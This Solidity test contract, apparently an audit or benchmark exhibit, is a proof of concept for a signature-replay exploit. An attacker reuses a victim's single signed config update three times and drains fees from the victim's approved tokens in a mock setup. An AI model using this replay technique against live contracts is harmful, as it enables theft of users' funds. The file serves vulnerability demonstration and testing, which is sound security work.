// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_268_L11_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xB0B;
    uint256 private constant FEE = 100e18;
    uint256 private constant VICTIM_FUNDS = 500e18;
    string private constant UPDATED_CONFIG = "updated-config";
    string private constant SERVER = "app.crestal.network";

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), FEE);
    }

    function _createVictimAgent(address victim) private returns (bytes32 projectId, bytes32 requestID) {
        projectId = bytes32(uint256(0x1234));
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposal", workerAddress, "server", address(mockToken)
        );
    }

    function _sign(uint256 pk, bytes32 projectId) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, UPDATED_CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupPayment();

        mockToken.mint(victim, VICTIM_FUNDS);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        (bytes32 projectId, bytes32 requestID) = _createVictimAgent(victim);
        bytes memory sig = _sign(VICTIM_PK, projectId);

        uint256 beforeBal = mockToken.balanceOf(victim);
        for (uint256 i = 0; i < 3; i++) {
            vm.prank(attacker);
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), projectId, requestID, UPDATED_CONFIG, sig
            );
        }
        uint256 afterBal = mockToken.balanceOf(victim);

        assertEq(beforeBal - afterBal, 3 * FEE, "replay did not drain victim");
        assertEq(
            mockToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            3 * FEE,
            "fee wallet not credited"
        );
    }
}
